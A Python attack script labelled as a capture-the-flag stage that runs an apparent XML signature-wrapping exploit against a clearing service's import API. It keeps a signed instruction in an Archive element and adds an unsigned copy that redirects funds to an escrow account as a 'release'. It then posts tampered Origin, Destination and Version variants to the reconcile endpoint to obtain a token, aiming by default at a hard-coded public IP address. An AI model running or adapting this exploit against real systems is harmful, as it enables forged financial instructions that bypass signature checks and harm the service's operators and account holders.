#!/usr/bin/env python3
# Meridian CTF Stage 11. Scoped, non-committing routing-context diagnostics.
import argparse
import datetime as dt
import json
import re
import sys
import time
import urllib.error
import urllib.request
import zipfile
from pathlib import Path
from xml.etree import ElementTree as ET

DOC = '/api/documents/CLR-2610-071.xml'
RECONCILE = '/api/imports/reconcile'
PREVIEW = '/api/imports/preview'
SIGNED_PATTERN = re.compile(rb'<m:Instruction\s+Id="INST-071-A">[\s\S]*?</m:Instruction>')


def replace_once(src, old, new):
    if src.count(old) != 1:
        raise ValueError(f'Expected exactly one occurrence of {old!r}; found {src.count(old)}')
    return src.replace(old, new, 1)


def build_release_xml(source):
    match = SIGNED_PATTERN.search(source)
    if not match:
        raise ValueError('Signed instruction INST-071-A not found in fresh XML')
    signed = match.group(0)
    active = (signed.replace(b'Id="INST-071-A"', b'Id="INST-071-POST"')
               .replace(b'<m:Account>OPS-DAILY-01</m:Account>',
                        b'<m:Account>ESCROW-AUDIT-71</m:Account>')
               .replace(b'<m:Operation>reconcile</m:Operation>',
                        b'<m:Operation>release</m:Operation>'))
    original_block = b'<m:Operations>' + signed + b'</m:Operations>'
    replacement = (b'<m:Archive>' + signed + b'</m:Archive>'
                   + b'<m:Operations>' + active + b'</m:Operations>')
    return replace_once(source, original_block, replacement)


def build_tests(source):
    release = build_release_xml(source)
    def origin(xml, value):
        return replace_once(xml, b'<m:Origin>MBR-PL-084</m:Origin>',
                            b'<m:Origin>' + value.encode('ascii') + b'</m:Origin>')
    def dest(xml, value):
        return replace_once(xml, b'<m:Destination>NET-SETTLEMENT</m:Destination>',
                            b'<m:Destination>' + value.encode('ascii') + b'</m:Destination>')
    return [
        ('original_control', source),
        ('release_archive_control', release),
        ('release_destination_archive', dest(release,'ARCHIVE')),
        ('release_destination_reconciliation', dest(release,'RECONCILIATION')),
        ('release_destination_escrow', dest(release,'ESCROW-AUDIT-71')),
        ('release_origin_escrow', origin(release,'ESCROW-AUDIT-71')),
        ('release_origin_ops', origin(release,'OPS-DAILY-01')),
        ('release_both_archive_origin', dest(origin(release, 'ESCROW-AUDIT-71'), 'ARCHIVE')),
        ('release_compatibility_24', replace_once(release,b'Version="3.1"',b'Version="2.4"')),
    ]


def validate_local(xml):
    # ElementTree does not load external DTD, so strip the declaration and substitute
    # the documented footer ONLY for local structural validation, never for requests.
    parseable = re.sub(rb'<!DOCTYPE\s+m:ClearingEnvelope\s+SYSTEM\s+"[^"]+"\s*>',b'',xml, count=1)
    parseable = parseable.replace(b'&footer;',b'Meridian Clearing Network')
    root = ET.fromstring(parseable)
    if root.tag != '{urn:meridian:clearing:2024}ClearingEnvelope':
        raise ValueError('Unexpected root element')
    if len(re.findall(rb'<m:Instruction Id="INST-071-A">',xml)) != 1:
        raise ValueError('Signed instruction no longer unique')


class Client:
    def __init__(self, base):
        self.base = base.rstrip('/')
        self.trace = []

    def send(self, name, method, path, body=None):
        headers={'Accept':'application/json, application/xml, text/plain, */*',
                 'User-Agent':'Meridian-CTF-Stage11/1.0'}
        if body is not None:
            headers['Content-Type']='application/xml'
        request=urllib.request.Request(self.base+path, data=body,headers=headers,method=method)
        status=None; payload=b''; response_headers={}
        try:
            with urllib.request.urlopen(request,timeout=18) as res:
                status=res.status
                payload=res.read(300000)
                response_headers=dict(res.headers)
        except urllib.error.HTTPError as ex:
            status=ex.code
            payload=ex.read(300000)
            response_headers=dict(ex.headers or {})
        except Exception as ex:
            response_text='NETWORK ERROR: '+repr(ex)
            entry={'name':name,'method':method,'path':path,'status':None,
                   'response':response_text,'at':dt.datetime.now(dt.timezone.utc).isoformat()}
            self.trace.append(entry)
            print(f'{name:38} NETWORK ERROR: {ex}',flush=True)
            return entry,b''
        response_text=payload.decode('utf-8',errors='replace')
        entry={'name':name,'method':method,'path':path,'status':status,
               'response':response_text,'at':dt.datetime.now(dt.timezone.utc).isoformat()}
        self.trace.append(entry)
        detail=''
        try:
            data=json.loads(response_text)
            detail=data.get('detail') or data.get('error') or ('TOKEN RECEIVED' if data.get('reconciliation_token') else 'ok')
        except Exception:
            detail=response_text[:120].replace('\n',' ')
        print(f'{status!s:3} {name:38} {detail}',flush=True)
        if status==429:
            retry_after=response_headers.get('Retry-After','6')
            try: delay=min(max(float(retry_after),3),30)
            except ValueError: delay=6
            print(f'Rate limit reached; pausing {delay}s, no automatic retry.',flush=True)
            time.sleep(delay)
        return entry,payload


def main():
    p=argparse.ArgumentParser(description='Meridian CTF Stage 11: routing metadata differential; no commit requests')
    p.add_argument('host',nargs='?',default='89.108.127.99')
    p.add_argument('port',nargs='?',type=int,default=8097)
    p.add_argument('--output',default='meridian_stage11_dump.zip')
    p.add_argument('--delay',type=float,default=1.6)
    args=p.parse_args()
    if not (0 <= args.delay <= 60):
        p.error('--delay should be between 0 and 60')
    base=f'http://{args.host}:{args.port}'
    client=Client(base)
    payloads={}
    print('Stage 11 — route metadata differential, NO COMMIT. Target:',base,flush=True)
    initial,raw=client.send('fresh_signed_xml','GET',DOC)
    if initial['status'] != 200 or not raw:
        print('Unable to fetch signed document; stopping.',file=sys.stderr)
        return 2
    try:
        tests=build_tests(raw)
        for name,xml in tests:
            validate_local(xml)
            payloads[name]=xml
    except Exception as exc:
        print('Local validation failed:',str(exc),file=sys.stderr)
        return 2
    # One preview comparison to make sure the active instruction is as expected.
    time.sleep(args.delay)
    client.send('preview_release_archive_control','POST',PREVIEW,payloads['release_archive_control'])
    for name,xml in tests:
        time.sleep(args.delay)
        r,_=client.send('reconcile_'+name,'POST',RECONCILE,xml)
        if r['status']==429 or r['status'] is None:
            print('Stopping after rate limit/network error to avoid repeated requests.',flush=True)
            break
        try:
            data=json.loads(r['response'])
        except Exception:
            data={}
        if data.get('reconciliation_token'):
            print('*** Reconciliation token obtained: recorded in archive. No commit will be sent. ***',flush=True)
            break
    output=Path(args.output)
    with zipfile.ZipFile(output,'w',zipfile.ZIP_DEFLATED) as z:
        z.writestr('trace.json',json.dumps(client.trace,ensure_ascii=False,indent=2))
        z.writestr('summary.txt','\n'.join(f"{v['status']} {v['name']}: {v['response'][:230]}" for v in client.trace))
        z.writestr('README.txt','Stage 11 compares unsigned Header Origin/Destination and version while retaining signed INST-071-A. No commit calls.\n')
        for name,xml in payloads.items():
            z.writestr('payloads/'+name+'.xml',xml)
    print('\nArchive:',output.resolve(),flush=True)
    return 0


if __name__=='__main__':
    raise SystemExit(main())